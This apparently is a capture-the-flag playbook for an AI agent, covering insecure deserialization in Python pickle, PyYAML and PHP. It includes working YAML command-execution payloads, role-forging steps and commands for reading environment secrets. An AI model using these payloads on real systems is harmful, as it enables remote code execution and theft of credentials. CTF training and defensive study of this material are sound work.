# Attack Guide: Insecure Deserialization
Tags: insecure_deserialization, deserialization, pickle, unserialize, marshalling, yaml

## Strategy
1. Look for cookies, hidden form fields, or file uploads that accept serialized data.
2. Base64-decode any suspicious cookies — check for Python pickle, PHP serialized, YAML, or Java objects.
3. Craft a malicious serialized payload that executes a command.
4. Send it back via the same channel (cookie, form field, file upload).

## Python Pickle RCE
1. Use compute action: operation="pickle_rce", value="cat /flag.txt" — generates base64-encoded malicious pickle.
2. Upload with: params={"file": "FILE:evil.pkl:BASE64:<the_base64_from_compute>"}
3. Or if the cookie accepts pickle: base64-decode the cookie, identify pickle format, then send the RCE pickle as the cookie value.

## YAML Deserialization (PyYAML unsafe_load / yaml.load)
Very common in CTF! If cookies or form fields contain YAML-serialized data:
1. Use compute action: operation="yaml_payload", value="cat /flag.txt" — generates YAML RCE payloads.
2. Common payloads (try each):
   - !!python/object/apply:os.system ['cat /flag.txt']
   - !!python/object/apply:subprocess.check_output [['cat', '/flag.txt']]
   - !!python/object/apply:os.popen ['cat /flag.txt']
3. Base64-encode the payload if the cookie is base64-encoded.
4. URL-encode if sent via form field or query param.
5. The hint "env is key" means the flag is in environment variables: try value="env" or value="printenv".

## PHP Deserialization
1. Look for cookies/params containing PHP serialized strings: O:4:"User":2:{...} or a:2:{...}
2. Use compute tool: operation="php_serialize_forge" to modify the object fields.
3. Typically: change role from "user" to "admin", or is_admin from false to true.
4. Look for magic methods: __wakeup(), __destruct(), __toString() that execute code.
5. Check /source, html_comments, or error messages for class names and properties.

## Key Flag Locations
- /flag.txt, /app/flag.txt, /tmp/flag, /root/flag.txt
- Environment: env, printenv, cat /proc/self/environ
